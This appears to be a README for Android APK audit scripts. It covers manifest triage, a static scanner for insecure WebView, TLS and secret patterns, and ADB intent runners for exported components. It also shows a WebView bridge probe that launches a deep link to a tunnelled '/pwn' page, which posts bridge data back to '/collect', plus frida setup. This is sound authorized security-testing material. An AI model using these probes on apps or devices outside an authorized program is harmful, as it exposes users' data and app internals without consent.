# Static and dynamic APK triage scripts

These scripts live in `E:/audit/android-apk` on this host and turn the first pass of an APK review into repeatable commands. They are triage tools, not finding engines: every output still needs manual verification against the checklist.

| Script | Purpose |
|---|---|
| `apk_manifest_triage.py` | Parse APK, apktool directory, or XML manifest; list exported components, permissions, deep links, and application flags. |
| `adb_component_runner.py` | Generate or execute ADB tests for exported activities, services, receivers, and providers. |
| `static_pattern_scanner.py` | Scan decompiled Java/Kotlin or smali for WebView, deep-link, secret, crypto, TLS, and code-loading patterns. |

## APK acquisition and identity

- Prefer the Play Store build extracted on a device, a program-provided APK, or a trusted mirror. APKMirror blocks automated fetches with Cloudflare; a manual browser download is the reliable path there. APKTurbo and APK Mods often only redirect to Google Play. The reliable no-browser path is Play Store on a device, APK Extractor, then `adb pull /sdcard/ExtractedApks/<file>.apk`.
- Verify identity before analysis: `aapt2 dump badging app.apk | head -6` for package and version, `sha256sum` for the file hash, and `apksigner verify --print-certs app.apk` for the signer. Compare the signer SHA-256 across versions; a mirror with a different certificate is not the target app.
- Verify the current in-scope `versionName` before dynamic work. A flow found on an older build is a lead, not a finding; if the latest build is unavailable, keep it UNRESOLVED.
- A split bundle (`.xapk`, `.apks`, `.apkm`) is a ZIP. The base APK is enough for manifest and static review; use `adb install-multiple -r base.apk config.*.apk` for dynamic testing.
- A hardcoded Google API key is not automatically a finding. Check whether it is package/signature restricted and whether the program excludes hardcoded keys before spending time on it.

## Static scanner

Default is jadx, which gives readable Java/Kotlin and is best for logic review.

```bash
python E:/audit/android-apk/static_pattern_scanner.py app.apk \
  -o E:/audit/<target>/static-scan.md \
  --json E:/audit/<target>/static-scan.json
```

For large or obfuscated APKs, scan smali instead. This is faster and survives R8/ProGuard naming better.

```bash
python E:/audit/android-apk/static_pattern_scanner.py app.apk --mode smali \
  -o E:/audit/<target>/static-smali.md
```

A directory of already-decompiled sources works the same way:

```bash
python E:/audit/android-apk/static_pattern_scanner.py E:/audit/<target>/jadx
python E:/audit/android-apk/static_pattern_scanner.py E:/audit/<target>/apktool
```

The scanner also runs a line-window dataflow heuristic: a variable assigned from `getDataString`, `getData`, `getStringExtra`, or `getQueryParameter` and reaching `loadUrl`, `loadDataWithBaseURL`, `evaluateJavascript`, `Intent.parseUri`, or `Uri.parse` within 80 lines is reported as `flow_*`. It is a lead generator, not proof; verify the variable's source and that the sink is reachable from an exported entry point.

### Noise control

- The scanner skips large libraries by default: androidx, kotlin, kotlinx, JetBrains, Material, Gson, Protobuf, RxJava, Dagger, Logback, BouncyCastle, Apache, Jackson, SLF4J, OkHttp. Use `--include-libs` only when the finding is inside a library.
- Smali crypto patterns use an 800-character context window. `Cipher.getInstance` is reported only when AES/ECB, DES, or RC4 appears nearby; `MessageDigest.getInstance` only when MD5 or SHA-1 appears nearby. Without context, these patterns are almost all false positives.
- Generic `TrustManager` and `HostnameVerifier` references are not findings. OkHttp's `OkHostnameVerifier` is secure, and every custom TLS stack references the interfaces. Require an explicit insecure implementation, such as `verify(...) { return true; }` or an empty `checkServerTrusted`, or inspect the implementation by hand.
- Secrets are redacted to `[REDACTED]` in the snippet. Confirm the key is live before reporting; a hardcoded key with no reachable impact is usually low or non-qualifying.
- The smali WebView file-access pattern flags any `setAllowFileAccess(Z)` call. Read the preceding `const/4` or `const` register value: `0x0` is false and safe. A HIGH with a false argument is a scanner false positive.
- Twenty matches per pattern per file is the default cap. A large app can still produce dozens of review candidates from command execution and deep-link handling.

### Pitfalls

- `apktool d -s` skips smali decoding. If the next step is smali scanning, omit `-s`; the output then contains `smali*/` trees.
- A recursive `grep -R` or `du -sh` over a decoded tree with 20k+ smali files can exceed the foreground timeout. Use the scanner or `search_files` with a narrow path and `file_glob`.
- Regex scans do not prove reachability. A WebView bridge pattern is only interesting when attacker-controlled input reaches it; a crypto pattern is only interesting when the key or IV is predictable.
- Jadx can fail or produce partial output on hardened apps. If no `.java` files appear, fall back to `--mode smali`.
- Manifest entry classes can live in `smali_classes2`, `smali_classes3`, and later trees, not only `smali/`. Search the whole decoded tree for the manifest class name before concluding the class was removed by the packer.
- An exported receiver listening for a protected system broadcast is not a third-party attack surface. `MY_PACKAGE_REPLACED` and `DOWNLOAD_COMPLETE` are examples; confirm the action's protection level before treating the receiver as reachable.
- Exported SDK providers are often stubs. `FacebookContentProvider.openFile` always throws `FileNotFoundException`; read the implementation and `query` before reporting an exported-provider data leak.

## Dynamic component runner

Dry-run first. It prints every command without touching the device.

```bash
python E:/audit/android-apk/adb_component_runner.py app.apk
```

Execute, usually filtered to the surface under review:

```bash
python E:/audit/android-apk/adb_component_runner.py app.apk --run \
  --only activity --component MainActivity --max-components 1
```

It generates:

- Activities: explicit `am start -W -n pkg/component` and, for each deep link, an implicit and an explicit `am start -a android.intent.action.VIEW -d <url>`.
- Services: `am startservice` or `am start-foreground-service`, followed by `stopservice` as cleanup.
- Receivers: explicit `am broadcast` with each declared action, or an explicit broadcast without an action.
- Providers: `content query --uri content://<authority>`, read-only by default.

### Safety and interpretation

- Default is dry-run. `--run` executes on the attached device; use a test device or emulator, never a primary account.
- Providers are read-only. Do not add insert, update, or delete commands without a known schema and a disposable test data set.
- `Status: ok` means the intent resolved, not that the target component handled it. Read the `Activity:` line: a deep link can land in Chrome or the permission controller instead of the app. Follow the URL and the extras manually.
- Some activities need login or extras and will return an error even though the surface is valid. Treat an error as a routing data point, not a refutation by itself.
- Background service starts can be blocked on Android 8+. A failure there is expected and does not close the surface.
- The runner exposes surfaces, not findings. The PoC still needs a victim impact and, for root-restricted programs, a non-root reproduction.

## WebView deep-link probe

Use this only on programs that accept dynamic evidence. For a static-only program, the probe can explain behavior but cannot produce a payable finding.

The bundled `scripts/webview_bridge_probe.py` serves a page that enumerates configured bridge names plus window properties matching common bridge patterns. For each bridge it reports own and prototype properties, function arity, a short source head, and a heuristic split between read-only and write-like method names. It never calls a bridge method. Run it on the host, expose it with a tunnel, then launch the exported deep link with a unique nonce:

```bash
python <skill>/scripts/webview_bridge_probe.py --port 8000 --bridges payments,xoox,mixpanel
cloudflared tunnel --url http://localhost:8000 --no-autoupdate
adb shell am start -W -n <pkg>/<exported-activity> \
  -d "https://<tunnel>.trycloudflare.com/pwn?nonce=$(date +%s)"
```

Summarize the JSONL log with the bundled helper:

```bash
python <skill>/scripts/summarize_probe_log.py probe.log
```

Test matrix, in order: T1 warm after login, T2 cold after `am force-stop`, T3 fresh after `pm clear` plus login. Use a unique nonce per attempt and repeat each state three times before calling it refuted. A full T1-T3 host helper can chain verification, install, the three states, evidence capture, and summary, but keep the login step manual. Never automate credentials or 2FA.

Read `probe.log`:

| Observation | Meaning |
|---|---|
| `GET /pwn` only | URL loaded; no bridge proof. Could be an open redirect or a WebView without exposed objects. |
| `GET /pwn` plus `POST /collect` with `payments.type=object` | Bridge is exposed. Lead is strong; enumerate keys, do not call write methods. A read-only candidate plus a concrete data access is the next gate. |
| No `GET` after three attempts | Refuted for that entry point and app state. |

Capture `probe.log`, filtered logcat, `dumpsys activity activities`, `dumpsys window`, and a screenshot per attempt. A single fetch without the saved server log and bridge result is not evidence; mark it UNRESOLVED.

## Windows invocation pitfalls

- `.exe` tools such as `adb`, `emulator`, and `java` work through PATH. `.bat` tools such as `sdkmanager`, `avdmanager`, and `jadx` are not command-lookup executable in git-bash even when their directory is on PATH. Call them through `cmd /c "E:\...\tool.bat" ...`, or source `E:/audit/android-apk/env.sh`, which defines shell functions for them.
- `avdmanager create avd` accepts `-k system-images;android-35;google_apis;x86_64` without quotes when the whole command is passed to `cmd /c`. Quoting the package path or adding `--sdk_root` can produce a misleading "Package path is not valid" or the help text.
- `adb root` works on the Google APIs image. `adb remount` fails with "Device must be bootloader unlocked", so do not depend on it for a system CA.
- Frida server can run directly after `adb root`; `su -c` syntax may fail on the emulator image. Start it with `adb shell "setsid /data/local/tmp/frida-server >/dev/null 2>&1 &"` and confirm with `frida-ps -U`.
- `apk-mitm` installs into the npm global prefix, which is `E:/usr/local` on this host. Add that directory to PATH before invoking it.
